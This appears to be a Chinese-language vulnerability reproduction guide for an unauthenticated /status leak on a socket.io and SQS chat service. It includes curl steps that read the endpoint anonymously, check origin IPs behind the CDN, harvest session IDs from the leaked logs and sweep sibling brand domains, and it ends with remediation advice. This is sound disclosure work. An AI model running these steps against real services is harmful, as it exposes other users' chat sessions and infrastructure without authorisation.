# 聊天服务 /status 零鉴权信息泄露（socket.io + SQS 后端）

## 一、指纹与适用面

命中该服务的三个特征（任一为强特征）：

1. **/status 响应形态**：`HTTP 200` + `content-type: text/plain`，正文首行是
   `hostname: ip-<a>-<b>-<c>-<d>.<region>.compute.internal`（AWS 内网 FQDN，直接给出私有网段），
   紧随 `time:`、`os up time: <秒>s (<小时> hrs)`，然后是一组 `# total requests` /
   `# status requests` / `# 404 requests` / `# Messages` / `# SQS reads` 计数器，
   最后是 `Recent Logs:` 段落。
2. **同主机的 socket.io v4 握手**：匿名发 `GET /socket.io/?EIO=4&transport=polling`，
   返回 `0{"sid":"...","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":20000}`。
3. **同主机的 404 形态**：随机路径返回 `404` + 十几字节 `Page Not Found`（应用级兜底，非 CDN 错误页）。

服务架构（可从泄露内容直接推断）：SQS 队列驱动的聊天后端 + 前端 socket.io 长连接，
多品牌域名共享同一实例（同一台 EC2，公网域名只是 vhost/证书不同）。

## 二、前置条件

- 目标 443/TCP 公网可达；**无需任何凭据**（无 Cookie、无 Authorization、无 Token、无账号）。
- 执行机必须能直连：`curl --noproxy '*'`（或 `requests(trust_env=False)`）。
  平台/本机 mitm 代理会超时或改写响应，是最常见的假阴性来源。
- 若目标有 CDN 前置（响应头 `server: cloudflare` / `cf-ray`），仍可用
  `--resolve <host>:443:<源站IP>` 验证源站是否同样暴露；源站通常只开 443。

## 三、复现步骤

### 1) 主判据：匿名读取 /status

```bash
H='https://chat.<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k -m 25 --noproxy '*' -A "$UA" -D hdr.txt -o status_full.txt \
     -w 'HTTP=%{http_code} SIZE=%{size_download} IP=%{remote_ip}\n' "$H/status"

head -5 status_full.txt
```

期望（命中）：

```
HTTP/2 200
content-type: text/plain
content-length: 34xxx

hostname: ip-10-0-33-138.ap-southeast-1.compute.internal
time: 2026-11-12T20:02:04.023Z
os up time: 28266379.59s (7851.77 hrs)

# total requests: 4253905
# status requests: 3776455
# Messages: 317312
# SQS reads: 3022369
```

> `content-length` 在 34KB 量级、每次请求略有增长是正常现象（日志在滚动追加），
> 因此不能用"字节数固定"当判据，详见第 4 步。

### 2) 阴性对照（必做，排除 catch-all 假阳性）

```bash
curl -sS -k -m 20 --noproxy '*' -o neg.txt \
     -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "$H/a-random-nonexistent-path-xyz"
cat neg.txt
```

期望 `HTTP=404 SIZE=14` + `Page Not Found`。
若随机路径同样返回 200 且大体积 → 说明 `/status` 只是兜底页，**结论作废**。

### 3) 源站等价面（证明无 CDN 隔离、暴露面不可被 CDN 策略收敛）

```bash
for IP in <源站IP1> <源站IP2>; do
  curl -sS -k -m 20 --noproxy '*' --resolve "chat.<target>:443:$IP" \
       -o /dev/null -w "IP=$IP HTTP=%{http_code} SIZE=%{size_download}\n" \
       "https://chat.<target>/status"
done
```

命中：每个源站 IP 都是 `HTTP=200` 且体积与边界一致；此时响应头是 `server: nginx`
（不是 CDN），说明端点直接绑在源站主机上。

### 4) 泄露量与活体证明

```bash
grep -oE '\[HD[0-9a-f]{32}\]' status_full.txt | sort -u | wc -l   # 不同会话 ID 数
wc -l status_full.txt                                             # 日志行数
grep -E '^# (total requests|status requests|SQS reads|Messages)' status_full.txt

sleep 10
curl -sS -k -m 25 --noproxy '*' "$H/status" | grep -E '^# (total requests|SQS reads)'
```

判据：
- `total requests` / `SQS reads` 在两次取样间**单调递增** → 真实运行中的服务，不是静态伪造页/固定蜜罐文案。
- `os up time` 同步增长 → 同一进程持续运行。
- 日志中出现 **验证者自身行为**（例如发起一次 socket.io 连接后，
  日志新增 `[INFO] Disconnect the socket without a valid chat id.`，时间戳与请求精确对应）→ 铁证。

### 5) 横向：同套多品牌实例

```bash
for B in <brand1> <brand2> <brand3>; do
  curl -sS -k -m 20 --noproxy '*' -o "/tmp/s.$B" \
       -w "$B HTTP=%{http_code} SIZE=%{size_download}\n" "https://chat.$B/status"
  sed -n '1p' "/tmp/s.$B"
done
```

判据：多个品牌域均 200 + 同一行 `hostname:` → 同一套多租户聊天基础设施，
影响面大于单一域名（修复需在共享实例上统一处理）。

### 6) 可选：socket.io 面（当前不构成越权，仅作记录）

```bash
curl -sS -k --noproxy '*' "$H/socket.io/?EIO=4&transport=polling"
```

匿名握手会成功并返回 `sid`，但进入聊天房间需要有效 chat id；日志会记录
`Disconnect the socket without a valid chat id.`。
**本步骤未验证出越权读取消息**，不要把它当结论写进报告。

## 四、判据汇总（四条同时成立才算命中）

| # | 判据 | 反例 |
|---|------|------|
| 1 | `/status` 无凭据返回 200 + `text/plain`，首行 `hostname: ip-*.compute.internal` | 401/403，或返回 HTML 外壳 |
| 2 | 随机路径返回应用级 404（十几字节） | 随机路径同样 200 大体积 = catch-all |
| 3 | 两次取样计数器单调递增，且能记录自身请求 | 字节数与计数器完全不变 = 静态页 |
| 4 | `--resolve` 到源站 IP 同样 200（如有 CDN） | 只有 CDN 边缘 200、源站 000/403 |

## 五、泄露内容与影响链

- `hostname: ip-10-0-33-138.ap-southeast-1.compute.internal`
  → AWS 私有网段 `10.0.33.0/24`、部署 region `ap-southeast-1`、EC2 内部命名规则。
  可直接支撑后续内网横向的网段假设（注意：**仅信息，不构成内网可达**）。
- `# total requests / # status requests / # 404 requests / # Messages / # SQS reads`
  → 业务量级与架构（SQS 队列驱动），可用于估算真实活跃用户规模、判断环境是生产还是测试。
- `os up time` → 实例运行时长，可推断补丁窗口/是否长期未重启。
- `Recent Logs:`（滚动窗口约 3 天，500+ 行）：
  - `[HD<32hex>]` 是前端 `/?chat=<chatId>` 使用的**会话凭据**，日志外泄即他人会话标识外泄；
  - 新产生的用户会话 ID 会持续外泄，不是一次性历史数据；
  - 日志还能实时反映任何人对该服务的连接行为（可用于判断是否有其他人在测）。

## 六、修复建议（供报告引用）

1. `/status` 迁到内网监听或加鉴权（IP allowlist / mTLS / basic auth），不与业务同 vhost 公开。
2. 日志中不得打印会话 ID 等可复用凭据，只打哈希前缀。
3. 多品牌共享实例时，避免把运维面绑到每个品牌的公网 443 vhost 上。
4. 若必须保留健康检查，输出仅 `ok` / 版本号，不含 hostname、计数器与日志。

## 七、失败排查

| 现象 | 原因 |
|------|------|
| `000` / TLS EOF / 超时 | 走了 mitm 代理 → 加 `--noproxy '*'`，并 unset 所有 `*_proxy` |
| 200 但 body 是 HTML/固定壳 | 命中的是前置层兜底页，不是该服务 → 换 Host / 源站 IP / 兄弟实例 |
| 200 但计数器不变、日志不含自身行为 | 静态伪造页或蜜罐 → 按第 4 步连打两次比对 |
| 401/403 | 该实例已修复或加了鉴权 → 换兄弟品牌域、换源站 IP 再试 |
| `--resolve` 报证书错误 | 目标源站证书 CN 与域名不匹配 → 保留 `-k`，只用于判可达性 |